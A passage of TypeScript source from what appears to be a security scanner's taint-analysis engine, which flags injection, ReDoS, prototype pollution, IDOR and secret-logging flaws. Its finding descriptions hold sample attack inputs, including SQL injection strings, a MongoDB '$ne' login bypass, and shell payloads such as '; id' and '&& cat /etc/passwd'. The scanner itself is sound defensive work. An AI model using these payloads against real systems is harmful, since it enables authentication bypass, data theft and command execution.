            (/^(?:all|get|run|each|exec|prepare)$/.test(mName) && /(?:^|\.)\w*(?:db|database|sqlite|connection|conn)$/i.test(objName) && /['"](?:sqlite3|better-sqlite3|sqlite|node:sqlite)['"]/.test(sCode))) &&
          args.length >= 1 &&
          // `idempotency.execute(key, () => work())` runs the function.
          !(mName === 'execute' && args.length > 1 && args.some((a) => a.type === 'ArrowFunctionExpression' && ((a.params as AstNode[]) ?? []).length === 0))
        ) {
          const sqlArg = args[0];
          const sqlText = nodeText(sCode, sqlArg);
          const isParameterizedSafe =
            (sqlArg.type === 'StringLiteral' ||
              (sqlArg.type === 'TemplateLiteral' && ((sqlArg.expressions as AstNode[] | undefined) || []).length === 0)) &&
            args.length >= 2;
          if (!isParameterizedSafe) {
            const evalRes = evaluateExpr(sqlArg, curEnv);
            // `query({ sql: ... })` (mysql) and `query({ text: ... })` (pg)
            const sqlTaint = evalRes.value ?? evalRes.props?.get('sql') ?? evalRes.props?.get('text') ?? null;
            const namesDatabase = !(mName === 'execute' && /(?:executor|runner|sandbox|command|job|task|workflow|tool)s?$/i.test(objName)) && !/^(?:all|get|run|each|exec|prepare|one|oneOrNone|none|many|manyOrNone|any|result|multi|multiResult|unsafe|raw|fetchrow)$/.test(mName) || (mName === 'raw' && /^(?:knex|db|trx)$/i.test(objName)) ||
              (/(?:^|\.)\w*(?:db|database|sqlite|connection|conn)$/i.test(objName) && /['"](?:sqlite3|better-sqlite3|sqlite|node:sqlite)['"]/.test(sCode));
            // For `db.get(q)` and `t.any(q)` it is the text that shows a query is being run.
            const tainted = isUnsanitizedFor(sqlTaint, 'sql') && (namesDatabase || sqlTaint.inSql) ? sqlTaint : null;
            if (tainted && (tainted.inSql || /\b(?:SELECT|INSERT|UPDATE|DELETE|FROM|WHERE)\b/i.test(sqlText) || sqlArg.type !== 'ObjectExpression')) {
              // A wrapper that forwards its own parameter is not the bug: the caller that built the text is.
              const forwarded = sqlArg.type === 'Identifier' && curEnv.params?.has(String(sqlArg.name))
                ? [...tainted.steps].reverse().find((s) => s.label.startsWith('Passed to '))
                : undefined;
              const caller = forwarded ? graph.allModules.find((m) => m.file.path === forwarded.file)?.file : undefined;
              if (forwarded && caller) {
                emitFinding('TAINT-SQL-INJECTION', 'sql-injection', 'CWE-89', 'Critical', `SQL Injection: Untrusted Input Built Into a Query Run by .${mName}()`, 'Pass values as bound parameters instead of building them into the SQL text.', tainted, caller, forwarded.line, 0, forwarded.snippet);
              } else emitOnce({
                ruleId: 'TAINT-SQL-INJECTION',
                vulnFamily: 'sql-injection',
                sinkKey: `sql:${mName}:line:${line}`,
                title: `SQL Injection: Untrusted Input Flows into Database .${mName}()`,
                description: `Untrusted input (${tainted.sourceLabel}) propagates into a dynamically constructed SQL statement executed by \`.${mName}()\`.`,
                vulnerabilityCategory: 'SQL Injection',
                cweId: 'CWE-89',
                owaspCategory: 'A03:2021 Injection',
                severity: 'Critical',
                confidence: 'High',
                verificationStatus: 'Strong Evidence',
                verificationRationale: `Bounded inter-procedural taint trace confirmed flow from \`${tainted.sourceLabel}\` (${tainted.sourceFile}:${tainted.sourceLine}) into SQL sink \`.${mName}()\` without parameterization.`,
                engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                file: sFile.path,
                line,
                column: col,
                evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
                taintPath: makeFinalSteps(tainted, `SQL query sink (.${mName})`, sFile, line, fullSnippet),
                perspectives: getRulePerspectives('TAINT-SQL-INJECTION'),
                userFriendlyExplanation:
                  'User input is combined directly into a database SQL command instead of using placeholders (`$1`, `?`). An attacker can rewrite the query to steal or alter any table.',
                technicalExplanation:
                  'Dynamically interpolating untrusted values into SQL text allows attackers to terminate literals and append arbitrary SQL clauses.',
                attackScenario:
                  'An attacker sends `\' OR \'1\'=\'1` or a `UNION SELECT` payload to dump user accounts and password hashes.',
                potentialImpact: 'Complete database disclosure, unauthorized record modification, or full account takeover.',
                recommendedRemediation:
                  'Use parameterized prepared statements (`db.query("SELECT * FROM users WHERE id = $1", [id])`) or a parameterized query builder.',
                remediationExample: {
                  beforeLabel: 'Parameterized SQL query',
                  afterCode: 'const result = await db.query("SELECT id, email FROM users WHERE email = $1", [email]);',
                },
                verificationMethod: 'Submit SQL metacharacters (`\' OR 1=1 --`) and confirm the query treats them strictly as literal data.',
                references: [
                  { standard: 'CWE', id: 'CWE-89', label: 'SQL Injection' },
                  { standard: 'OWASP', id: 'A03:2021', label: 'Injection' },
                ],
                affectedComponents: ['Database Access Layer'],
              });
            }
          }
        }

        if (beCtx && isMember && mName && /^(?:select1?|evaluate|useNamespaces)$/.test(mName) && args.length >= 1 && /xpath/i.test(objName)) {
          const tv = evaluateExpr(args[0], curEnv).value;
          if (isUnsanitizedFor(tv, 'sql')) emitFinding('TAINT-XPATH-INJECTION', 'xpath-injection', 'CWE-643', 'High', 'XPath Injection: Untrusted Input Built Into an XPath Expression', 'Check the value against an allow-list, or bind it as an XPath variable.', tv, sFile, line, col, fullSnippet);
        }
        if (beCtx && mName === 'search' && args.length >= 2 && args[1].type === 'ObjectExpression' && /['"](?:ldapjs|ldapts)['"]/.test(sCode)) {
          const filter = (args[1].properties as AstNode[]).find((p) => (p.key as AstNode | undefined)?.name === 'filter');
          const tv = filter ? evaluateExpr(filter.value as AstNode, curEnv).value : null;
          if (isUnsanitizedFor(tv, 'sql')) emitFinding('TAINT-LDAP-INJECTION', 'ldap-injection', 'CWE-90', 'High', 'LDAP Injection: Untrusted Input Built Into a Search Filter', 'Escape the value for LDAP filters or check it against an allow-list.', tv, sFile, line, col, fullSnippet);
        }

        if (beCtx && isMember && mName && /^(?:test|exec|match|matchAll|replace|split|search)$/.test(mName)) {
          const onRegex = mName === 'test' || mName === 'exec';
          const regex = unwrapTsExpr((onRegex ? callee.object : args[0]) as AstNode | undefined);
          const pattern = regex?.type === 'RegExpLiteral' ? String(regex.pattern)
            : regex?.type === 'Identifier' ? curEnv.localRegexes.get(String(regex.name)) ?? getModRegexes(currentMod).get(String(regex.name)) : undefined;
          const subject = (onRegex ? args[0] : callee.object) as AstNode | undefined;
          if (pattern && subject && backtracksExponentially(pattern)) {
            const tv = evaluateExpr(subject, curEnv).value;
            if (tv) emitFinding('TAINT-REDOS', 'redos', 'CWE-1333', 'Medium', 'Regular Expression That Backtracks Exponentially Runs on Request Input', 'Rewrite the pattern so each repetition needs a separator, or limit the input length first.', tv, sFile, line, col, fullSnippet);
          }
        }

        if (beCtx && calleeName === 'RegExp' && args.length >= 1 && !/escape/i.test(nodeText(sCode, args[0]))) {
          const tv = evaluateExpr(args[0], curEnv).value;
          if (tv && !isUnsanitizedFor(tv, 'code')) provenSafeSinks.add(`${sFile.path}:${line}`);
          if (isUnsanitizedFor(tv, 'code')) emitFinding('BE-REGEXP-INJECTION', 'regexp-injection', 'CWE-1333', 'Medium', 'Regular Expression Built From Request Input', 'Escape the input before building the expression, or match it as plain text.', tv, sFile, line, col, fullSnippet);
        }

        // `_.set(obj, req.body.path, v)` walks a path the caller chose, `__proto__.x` included.
        if (beCtx && args.length >= 3 && /^(?:_|lodash)\.(?:set|setWith|update)$/.test(nodeText(sCode, node.callee as AstNode))) {
          const tv = evaluateExpr(args[1], curEnv).value;
          if (isUnsanitizedFor(tv, 'code')) emitPollution(tv, sFile, line, col, fullSnippet, mName!);
        }

        // AlaSQL runs text through the function itself.
        if (beCtx && args.length >= 1 && /^alasql(?:\.(?:promise|exec))?$/.test(nodeText(sCode, node.callee as AstNode))) {
          const tv = evaluateExpr(args[0], curEnv).value;
          if (isUnsanitizedFor(tv, 'sql')) emitFinding('TAINT-SQL-INJECTION', 'sql-injection', 'CWE-89', 'Critical', 'SQL Injection: Untrusted Input Run by AlaSQL', 'Pass values as the second argument and keep the statement fixed.', tv, sFile, line, col, fullSnippet);
        }

        // TypeORM query-builder clauses are raw SQL.
        if (beCtx && mName && /^(?:where|andWhere|orWhere|having|orderBy|addOrderBy|groupBy)$/.test(mName) && args.length >= 1 &&
          (args[0].type === 'TemplateLiteral' || args[0].type === 'BinaryExpression') && /createQueryBuilder/.test(sCode)) {
          const tv = evaluateExpr(args[0], curEnv).value;
          if (isUnsanitizedFor(tv, 'sql')) emitFinding('TAINT-SQL-INJECTION', 'sql-injection', 'CWE-89', 'Critical', `SQL Injection: Untrusted Input Built Into .${mName}()`, 'Bind values with parameters and allowlist column names.', tv, sFile, line, col, fullSnippet);
        }

        // Mail clients render the `html` part.
        if (beCtx && ((mName === 'sendMail' && args[0]?.type === 'ObjectExpression') || (/^(?:sendMail|sendEmail|send)$/.test(mName ?? '') && /^(?:ObjectExpression|Identifier)$/.test(args[0]?.type ?? '') && !isResponseReceiver && /\bhtml\s*[:,]/.test(sCode) && /\bto\s*[:,]/.test(sCode)))) {
          const tv = args[0].type === 'ObjectExpression' ? wholeOf(evaluateExpr((args[0].properties as AstNode[]).find((p) => p.type === 'ObjectProperty' && (p.key as AstNode).name === 'html')?.value as AstNode | undefined, curEnv)) : evaluateExpr(args[0], curEnv).props?.get('html') ?? null;
          // A mail client sends the text its user wrote; only text put into the project's own markup forges anything.
          if (isUnsanitizedFor(tv, 'html') && (mName === 'sendMail' && args[0].type === 'ObjectExpression' || tv.inHtml)) emitFinding('TAINT-REFLECTED-XSS', 'reflected-xss', 'CWE-79', 'Medium', 'Request Text Sent as the HTML Part of a Mail', 'Encode the value for HTML, or send it only in the text part.', tv, sFile, line, col, fullSnippet);
        }

        // `res.render(view, req.body)` lets the caller set template locals and engine options.
        if (beCtx && mName === 'render' && isResponseReceiver && args.length >= 2 && /^(?:Identifier|MemberExpression)$/.test(args[1].type)) {
          const tv = evaluateExpr(args[1], curEnv).value;
          const picked = tv?.steps.some((s) => /^Destructured property/.test(s.label));
          if (tv && !picked && /^req\.(?:body(?:\.\w+)?|query)$/.test(tv.sourceLabel)) emitFinding('TAINT-TEMPLATE-LOCALS', 'template-object-injection', 'CWE-73', 'High', 'Request Object Passed to a Template as Its Locals', 'Pass only named fields to the template.', tv, sFile, line, col, fullSnippet);
        }

        // Sensitive values that reach a logger through a variable or a helper.
        if (beCtx && mName && /^(?:log|info|warn|warning|error|debug|trace|fatal)$/.test(mName) && /^(?:(?:this\.)?(?:console|logger|log|winston|pino|_logger)|fastify\.log|(?:req|request)\.log)$/.test(objName)) {
          // Request text in a plain-text position can forge log lines. Objects are inspected or serialised with line breaks escaped.
          const texts: AstNode[] = [];
          const spread = (a: AstNode) => {
            if (a.type === 'Identifier' || a.type === 'MemberExpression' || a.type === 'OptionalMemberExpression') texts.push(a);
            else if (a.type === 'TemplateLiteral') (a.expressions as AstNode[]).forEach(spread);
            else if ((a.type === 'BinaryExpression' && a.operator === '+') || a.type === 'LogicalExpression') { spread(a.left as AstNode); spread(a.right as AstNode); }
          };
          args.forEach(spread);
          // A parameter declared `: string` is one field, however the framework handed it over.
          const oneString = (t: AstNode) => t.type === 'Identifier' && new RegExp(`\\b${String(t.name)}\\??\\s*:\\s*string\\b`).test(sCode);
          // `dto.email` of a parameter declared as a request DTO.
          const dtoField = (t: AstNode) => /MemberExpression$/.test(t.type) && (t.object as AstNode).type === 'Identifier' && new RegExp(`\\b${String((t.object as AstNode).name)}\\s*:\\s*\\w*D(?:to|TO)\\b`).test(sCode);
          // The HTTP parser refuses line breaks in headers and the request line; only decoding brings them back.
          const oneLine = (tv: TaintValue) => tv.sourceLabel === QUEUED_JOB || tv.steps.some((s) => s.label === SERIALISED) || (/^req\.(?:headers|url|originalUrl)\b/.test(tv.sourceLabel) && !tv.steps.some((s) => /^Passed through decodeURI/.test(s.label)));
          const forged = texts.map((t) => ({ t, tv: evaluateExpr(t, curEnv).value })).find(({ t, tv }) => isUnsanitizedFor(tv, 'log') && getMemberName(t) !== 'length'
            && /^req\./.test(tv.sourceLabel) && !oneLine(tv) && (oneString(t) || dtoField(t) || !(/^req\.(?:body|query|params|headers|cookies|session)$/.test(tv.sourceLabel) && !tv.steps.some((s) => /^Destructured property/.test(s.label)))));
          if (forged?.tv) emitFinding('TAINT-LOG-INJECTION', 'log-injection', 'CWE-117', 'Medium', 'Request Text Written to a Log Line', 'Strip line breaks, or log the value as a structured field.', forged.tv, sFile, line, col, fullSnippet);

          const logged: AstNode[] = [];
          const collect = (a: AstNode) => {
            if (a.type === 'Identifier') logged.push(a);
            else if (a.type === 'ObjectExpression') for (const p of (a.properties as AstNode[]) || []) collect((p.value ?? p.argument) as AstNode);
            else if (a.type === 'TemplateLiteral') (a.expressions as AstNode[]).forEach(collect);
            else if (a.type === 'BinaryExpression') { collect(a.left as AstNode); collect(a.right as AstNode); }
            else if (a.type === 'CallExpression' && nodeText(sCode, a.callee as AstNode) === 'JSON.stringify') (a.arguments as AstNode[]).forEach(collect);
          };
          args.forEach(collect);
          for (const id of logged) {
            const tv = evaluateExpr(id, curEnv).value;
            if (!isUnsanitizedFor(tv, 'log')) continue;
            const picked = tv.steps.map((s) => /^Destructured property "(.+)"$/.exec(s.label)?.[1]).filter(Boolean).pop();
            const whole = /^req\.(?:body|headers)$/.test(tv.sourceLabel) && !oneString(id);
            if (picked ? SENSITIVE_KEY.test(picked) : whole && (tv.inSql || !tv.plainPart)) {
              emitFinding('TAINT-SENSITIVE-LOG', 'sensitive-data-logging', 'CWE-532', 'Medium', 'Credential or Secret Written to Logs', 'Log identifiers only; drop passwords, tokens and authorization headers before logging.', tv, sFile, line, col, fullSnippet);
              break;
            }
          }
        }

        // The caller picks which response header is set.
        if (beCtx && args.length >= 2 && mName && /^(?:setHeader|header|set|append|appendHeader)$/.test(mName) && (isResponseReceiver || /^(?:reply|ctx)$/.test(receiverName))) {
          const tv = evaluateExpr(args[0], curEnv).value;
          if (isUnsanitizedFor(tv, 'code')) emitFinding('TAINT-HEADER-INJECTION', 'header-injection', 'CWE-113', 'Medium', 'Response Header Name Taken From Request Input', 'Set only header names from a fixed list.', tv, sFile, line, col, fullSnippet);
        }

        // Deep merge of a request object into an existing one.
        if (beCtx && args.length >= 2 && (/^(?:_|lodash)\.(?:merge|mergeWith|defaultsDeep)$/.test(nodeText(sCode, callee)) || (/^(?:merge|mergeWith|defaultsDeep|deepmerge)$/.test(calleeName) &&
          new RegExp(`(?:\\{[^}]*\\b${calleeName}\\b[^}]*\\}|\\b${calleeName})\\s*(?:from\\s*|=\\s*require\\(\\s*)['"](?:lodash[\\w/.-]*|deepmerge)['"]`).test(sCode)))) {
          const tv = args.slice(1).map((a) => evaluateExpr(a, curEnv).value).find(Boolean);
          if (tv) emitPollution(tv, sFile, line, col, fullSnippet, nodeText(sCode, callee));
        }

        // A protected handler that fetches or changes a record by id alone.
        if (beCtx && curEnv.unowned && mName && !ownMethod && /^(?:findOne|findUnique|findFirst|findById|findByPk|findOneBy|update|updateOne|delete|deleteOne|destroy|findByIdAndUpdate|findByIdAndDelete)$/.test(mName) && args.length >= 1 &&
          /(?:^|\.)(?:[A-Z]\w*|\w*(?:[Rr]epo|[Rr]epository|[Mm]odel)|(?:prisma|db)\.\w+)$/.test(objName)) {
          let filter = args[0];
          const where = filter.type === 'ObjectExpression' ? (filter.properties as AstNode[]).find((p) => (p.key as AstNode | undefined)?.name === 'where') : undefined;
          if (where) filter = where.value as AstNode;
          const keys = filter.type === 'ObjectExpression' ? (filter.properties as AstNode[]) : [];
          const byIdOnly = filter.type === 'Identifier' || filter.type === 'MemberExpression' || (keys.length > 0 && keys.every((p) => /^_?id$/.test(String((p.key as AstNode | undefined)?.name ?? ''))));
          if (byIdOnly) {
            const res = evaluateExpr(filter, curEnv);
            const tv = res.value ?? res.props?.values().next().value;
            if (tv) emitFinding('TAINT-IDOR', 'broken-access-control', 'CWE-639', 'High', 'Record Fetched or Changed by ID Without an Ownership Check', 'Filter by the caller as well as the id, or check ownership before returning or changing the record.', tv, sFile, line, col, fullSnippet);
          }
        }

        // ── SINK 2: NoSQL Injection (MongoDB / Mongoose) ──────────────────────
        if (beCtx && node.type === 'CallExpression' && mName && !ownMethod && !definesMethod(graph.modulesByPath.get(sinkMod.imports.get(objName)?.targetFilePath ?? '')?.file.content, objName, mName) && (NOSQL_SINKS.has(mName) || /^findById(?:And(?:Update|Delete))?$/.test(mName) || (mName === 'remove' && args[0]?.type === 'ObjectExpression')) && args.length >= 1) {
          const filterArg = args[0];
          const isCallback =
            filterArg.type === 'ArrowFunctionExpression' || filterArg.type === 'FunctionExpression';
          const hasMongoContext =
            /\b(?:mongoose|mongodb|MongoClient|Schema|ObjectId|collection|Model)\b/i.test(sCode) ||
            /(?:User|Account|Order|Product|Session|Document|Model|Collection|Db|db|col|Col)\b/.test(objName);
          const hasSqlOrmFileContext =
            /\b(?:sequelize|typeorm|@prisma\/client|prisma|knex|DataTypes|EntityRepository|getRepository)\b/i.test(
              sCode,
            ) &&
            !/\b(?:mongoose|mongodb|MongoClient)\b/i.test(sCode) &&
            !/\b(?:mongoose|mongodb)\b/.test(graph.modulesByPath.get(sinkMod.imports.get(objName)?.targetFilePath ?? '')?.file.content ?? '') &&
            !/\$where\b/.test(nodeText(sCode, filterArg));
          const isSqlOrmWhereQuery =
            hasSqlOrmFileContext ||
            (filterArg.type === 'ObjectExpression' &&
              ((filterArg.properties as AstNode[] | undefined) || []).some(
                (p) =>
                  p.type === 'ObjectProperty' &&
                  ((p.key as AstNode | undefined)?.name === 'where' ||
                    getStringValue(p.key as AstNode) === 'where'),
              ) &&
              !/\b(?:mongoose|mongodb|MongoClient)\b/i.test(sCode) &&
              !/\$where\b/.test(nodeText(sCode, filterArg)));

          if (!isCallback && !isSqlOrmWhereQuery && !isConstantLiteralNode(filterArg) && (!/^(?:find|remove|findById\w*)$/.test(mName) || hasMongoContext)) {
            const evalRes = evaluateExpr(filterArg, curEnv);
            // Also guard against SQL ORM `{ where: ... }` built in a variable or helper
            const isEvaluatedSqlWhereObj =
              evalRes.props?.has('where') &&
              evalRes.props.size === 1 &&
              !/\b(?:mongoose|mongodb|MongoClient)\b/i.test(sCode);
            // `$where` runs its text, so being a string is no protection there.
            const seen = wholeOf(evalRes);
            if (seen && !isUnsanitizedFor(seen, 'nosql') && !/\$where\b/.test(nodeText(sCode, filterArg))) provenSafeSinks.add(`${sFile.path}:${line}`);
            const hit = isEvaluatedSqlWhereObj ? null : getPropertyTaintOrWhole(evalRes, /\$where\b/.test(nodeText(sCode, filterArg)) ? 'code' : 'nosql');
            // A route parameter is always a string; only `$where` can still be injected through it.
            if (hit && !(/\breq\.params\b/.test(hit.taint.sourceLabel) && !/\$where\b/.test(nodeText(sCode, filterArg)))) {
              const tv = hit.taint;
              emitOnce({
                ruleId: 'TAINT-NOSQL-INJECTION',
                vulnFamily: 'nosql-injection',
                sinkKey: `nosql:${mName}:line:${line}`,
                title: `NoSQL Injection: Untrusted Input Flows into \`.${mName}()\` Filter${hit.propName ? ` (property: ${hit.propName})` : ''}`,
                description: `Untrusted input (${tv.sourceLabel}) propagates into MongoDB/Mongoose \`.${mName}()\` without scalar coercion or operator sanitization.`,
                vulnerabilityCategory: 'NoSQL Injection',
                cweId: 'CWE-943',
                owaspCategory: 'A03:2021 Injection',
                severity: 'Critical',
                confidence: 'High',
                verificationStatus: 'Strong Evidence',
                verificationRationale: `Bounded inter-procedural taint trace confirmed untrusted value from \`${tv.sourceLabel}\` (${tv.sourceFile}:${tv.sourceLine}) reaching NoSQL query \`.${mName}()\` without scalar validation.`,
                engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                file: sFile.path,
                line,
                column: col,
                evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
                taintPath: makeFinalSteps(tv, `NoSQL query sink (.${mName})`, sFile, line, fullSnippet),
                perspectives: getRulePerspectives('TAINT-NOSQL-INJECTION'),
                userFriendlyExplanation:
                  'Untrusted request data reaches a MongoDB/Mongoose query without forcing it to a plain string or number, allowing attackers to inject query operators like `{"$ne": null}`.',
                technicalExplanation:
                  'Unvalidated JSON payloads passed into MongoDB query predicates permit `$ne`, `$gt`, `$regex`, or `$where` operator injection.',
                attackScenario:
                  'An attacker sends `{"password": {"$ne": ""}}` to bypass login authentication or extract unauthorized records.',
                potentialImpact: 'Authentication bypass, unauthorized data disclosure, or mass record modification.',
                recommendedRemediation:
                  'Enforce strict scalar validation (`typeof x === "string"`, Zod `z.string()`, or `String(x)`) before building NoSQL filters and enable `sanitizeFilter`.',
                verificationMethod: 'Submit a JSON object containing `{"$ne": null}` and verify the server rejects non-scalar inputs.',
                references: [
                  { standard: 'CWE', id: 'CWE-943', label: 'Improper Neutralization of Special Elements in Data Query Logic' },
                  { standard: 'OWASP', id: 'A03:2021', label: 'Injection' },
                ],
                affectedComponents: ['NoSQL Database Query'],
              });
            }
          }
        }

        // ── SINK 3: OS Command Injection (Execution-Semantics & Branch-Aware) ──
        if (beCtx && isCall && args.length >= 1) {
          const cmdiStart = Date.now();
          const modCp = getModCpBindings(sinkMod);
          const cpBinding = resolveChildProcessCall(callee, sCode, modCp, curEnv.localCpAliases);
          if (cpBinding) {
            const shellOpt = inspectShellOption(args, sCode);
            const execArgEval = evaluateExpr(args[0], curEnv);
            const execTaintRaw = execArgEval.value;
            const execTainted = isUnsanitizedFor(execTaintRaw, 'cmd') ? execTaintRaw : null;

            // Evaluate argument array elements (args[1]) for `spawn`/`spawnSync`/`execFile`/`execFileSync`
            let argTaintRaw: TaintValue | null = null;
            let argTainted: TaintValue | null = null;
            const secondArg = args.length >= 2 ? unwrapTsExpr(args[1]) : undefined;
            if (secondArg && secondArg.type === 'ArrayExpression') {
              for (const el of (secondArg.elements as (AstNode | null)[] | undefined) || []) {
                if (!el) continue;
                const elEval = evaluateExpr(el, curEnv);
                if (elEval.value) {
                  if (!argTaintRaw) argTaintRaw = elEval.value;
                  if (isUnsanitizedFor(elEval.value, 'cmd')) {
                    argTainted = elEval.value;
                    break;
                  }
                }
              }
            } else if (secondArg && secondArg.type !== 'ObjectExpression' && secondArg.type !== 'ArrowFunctionExpression' && secondArg.type !== 'FunctionExpression') {
              const secondEval = evaluateExpr(secondArg, curEnv);
              if (secondEval.value) {
                argTaintRaw = secondEval.value;
                if (isUnsanitizedFor(secondEval.value, 'cmd')) {
                  argTainted = secondEval.value;
                }
              }
            }

            // Track context-appropriate sanitizer suppressions accurately
            if ((execTaintRaw && !execTainted) || (argTaintRaw && !argTainted)) {
              budget.findingsSuppressedBySanitizer++;
            }

            const shellBinInfo = isShellInterpreterBinary(args[0], sCode);
            const hasShellFlag = shellBinInfo.isShell && hasShellCommandExecutionFlag(secondArg, sCode);
            const primaryTainted = execTainted || argTainted;

            if (primaryTainted) {
              const risk = classifyCommandExecutionRisk({
                api: cpBinding.api,
                displayName: cpBinding.displayName,
                shellOption: shellOpt,
                executableTainted: Boolean(execTainted),
                argTainted: Boolean(argTainted),
                isShellBinary: shellBinInfo.isShell,
                shellBinaryName: shellBinInfo.binaryName,
                hasShellExecFlag: hasShellFlag,
                taintCertainty: primaryTainted.certainty,
              });

              if (risk.vulnerable) {
                const branchSummary =
                  primaryTainted.branchConditions.length > 0
                    ? ` Branch condition(s): ${primaryTainted.branchConditions.join(' -> ')}.`
                    : '';
                const certaintyNote =
                  primaryTainted.certainty === 'potential'
                    ? ' Flow is branch-dependent (may-taint along at least one reachable execution branch).'
                    : '';
                const extraEvidence =
                  primaryTainted.sourceFile !== sFile.path
                    ? [
                        buildCodeEvidence(
                          graph.modulesByPath.get(primaryTainted.sourceFile)?.file || sFile,
                          primaryTainted.sourceLine,
                          'Layer 3 — Bounded Inter-Procedural Taint Engine',
                          { note: `Untrusted input source (${primaryTainted.sourceLabel})` },
                        ),
                      ]
                    : undefined;

                emitOnce({
                  ruleId: 'TAINT-CMD-INJECTION',
                  vulnFamily: 'command-injection',
                  sinkKey: `cmd:${cpBinding.api}:line:${line}`,
                  title: `OS Command Injection: Untrusted Input Flows into \`${cpBinding.displayName}()\``,
                  description: `${risk.constructionEvidence} Source: \`${primaryTainted.sourceLabel}\` (${primaryTainted.sourceFile}:${primaryTainted.sourceLine}).${branchSummary}`,
                  vulnerabilityCategory: 'OS Command Injection',
                  cweId: 'CWE-78',
                  owaspCategory: 'A03:2021 Injection',
                  severity: risk.severity,
                  confidence: risk.confidence,
                  verificationStatus: risk.verificationStatus,
                  verificationRationale: `Bounded inter-procedural taint trace confirmed flow from \`${primaryTainted.sourceLabel}\` (${primaryTainted.sourceFile}:${primaryTainted.sourceLine}) into \`${cpBinding.displayName}()\` (${sFile.path}:${line}). ${risk.constructionEvidence}${certaintyNote}${branchSummary}`,
                  engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                  file: sFile.path,
                  line,
                  column: col,
                  evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', {
                    column: col,
                    note: risk.constructionEvidence,
                  }),
                  additionalEvidence: extraEvidence,
                  taintPath: makeFinalSteps(
                    primaryTainted,
                    `Command execution sink (${cpBinding.displayName}, ${risk.reasonCode})`,
                    sFile,
                    line,
                    fullSnippet,
                  ),
                  perspectives: getRulePerspectives('TAINT-CMD-INJECTION'),
                  userFriendlyExplanation:
                    'User-controlled text influences an operating-system command executed by the server. Attackers can inject shell metacharacters or alter the executed command to run arbitrary code.',
                  technicalExplanation: `${risk.constructionEvidence}${certaintyNote}${branchSummary}`,
                  attackScenario:
                    'An attacker supplies shell metacharacters (such as `; id`, `&& cat /etc/passwd`, or `$(whoami)`) in the untrusted input to execute arbitrary OS commands.',
                  potentialImpact: 'Full server takeover and Remote Code Execution (RCE).',
                  recommendedRemediation: risk.remediationHint,
                  verificationMethod:
                    'Verify shell invocation is eliminated (`execFile`/`spawn` with `shell: false` and argument array) and test that shell metacharacters (`;`, `|`, `$(...)`) are rejected or treated strictly as literal data.',
                  references: [
                    { standard: 'CWE', id: 'CWE-78', label: 'OS Command Injection' },
                    { standard: 'OWASP', id: 'A03:2021', label: 'Injection' },
                  ],
                  affectedComponents: ['Process Execution Layer'],
                });
              }
            }
          }
          budget.cmdiAnalysisDurationMs += Date.now() - cmdiStart;
        }

        // ── SINK 4: Dynamic Code Execution (eval, new Function, vm, dynamic require/import)
        if (args.length >= 1) {
          const isEval = node.type === 'CallExpression' && calleeName === 'eval';
          const isFuncCtor = calleeName === 'Function';
          const isVmExec =
            beCtx &&
            mName !== null &&
            ['runInNewContext', 'runInThisContext', 'runInContext', 'Script'].includes(mName) &&
            /\bvm\b/i.test(objName);
          const isDynImport =
            beCtx && node.type === 'CallExpression' && (calleeName === 'require' || callee?.type === 'Import');

          // Compiling an untrusted template *source* is code execution (SSTI); template data is not.
          const isTemplateCompile =
            beCtx &&
            node.type === 'CallExpression' &&
            (((mName === 'render' || mName === 'compile') && /^(?:ejs|pug)$/.test(objName)) ||
              (mName === 'compile' && /^handlebars$/i.test(objName)) ||
              (mName === 'renderString' && objName === 'nunjucks') ||
              (mName === 'template' && /^(?:_|lodash)$/.test(objName)) ||
              // `import * as dotT from 'dot'`: the local name is the project's choice.
              ((mName === 'compile' || mName === 'template') && /^\w+$/.test(objName) && new RegExp(`(?:\\bimport\\s+(?:\\*\\s+as\\s+)?${objName}\\s+from\\s*|\\b${objName}\\s*=\\s*require\\(\\s*)['"](?:dot|ejs|pug|handlebars)['"]`).test(sCode)));

          if (isEval || isFuncCtor || isVmExec || isDynImport || isTemplateCompile) {
            for (const arg of isTemplateCompile ? args.slice(0, 1) : args) {
              const evalRes = evaluateExpr(arg, curEnv);
              const tainted = isUnsanitizedFor(evalRes.value, 'code') ? evalRes.value : null;
              if (evalRes.value && !tainted) provenSafeSinks.add(`${sFile.path}:${line}`);
              if (tainted) {
                const api = isEval
                  ? 'eval'
                  : isFuncCtor
                    ? 'Function'
                    : isVmExec
                      ? `vm.${mName}`
                      : isTemplateCompile
                        ? `${objName}.${mName}`
                        : 'dynamic-module';
                const family = isDynImport ? 'dynamic-module-load' : 'dynamic-code-execution';
                emitOnce({
                  ruleId: 'TAINT-DYNAMIC-CODE-EXEC',
                  vulnFamily: family,
                  sinkKey: `exec:${api}:line:${line}`,
                  title: `Tainted Input Reaches Dynamic Code Execution Sink (\`${api}\`)`,
                  description: `Untrusted input (${tainted.sourceLabel}) propagates directly into \`${api}\`, enabling arbitrary code execution.`,
                  vulnerabilityCategory: 'Code Injection & Dynamic Execution',
                  cweId: 'CWE-95',
                  owaspCategory: 'A03:2021 Injection',
                  severity: isDynImport ? 'High' : 'Critical',
                  confidence: 'High',
                  verificationStatus: 'Strong Evidence',
                  verificationRationale: `Bounded inter-procedural taint trace confirmed untrusted data from \`${tainted.sourceLabel}\` (${tainted.sourceFile}:${tainted.sourceLine}) reaching dynamic code sink \`${api}\`.`,
                  engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                  file: sFile.path,
                  line,
                  column: col,
                  evidence: buildCodeEvidence(sFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
                  taintPath: makeFinalSteps(tainted, `Dynamic code sink (${api})`, sFile, line, fullSnippet),
                  perspectives: getRulePerspectives('TAINT-DYNAMIC-CODE-EXEC', { isFrontend: feCtx && !beCtx }),
                  userFriendlyExplanation:
                    `Untrusted data flows into \`${api}\`, which executes arbitrary JavaScript code supplied by an attacker.`,
                  technicalExplanation:
                    `Direct taint flow from \`${tainted.sourceLabel}\` into \`${api}\` allows arbitrary JavaScript execution in the runtime context.`,
                  attackScenario: 'An attacker supplies malicious JavaScript syntax that executes with application privileges.',
                  potentialImpact: feCtx && !beCtx ? 'Client-side XSS and session hijacking.' : 'Server-side Remote Code Execution (RCE).',
                  recommendedRemediation:
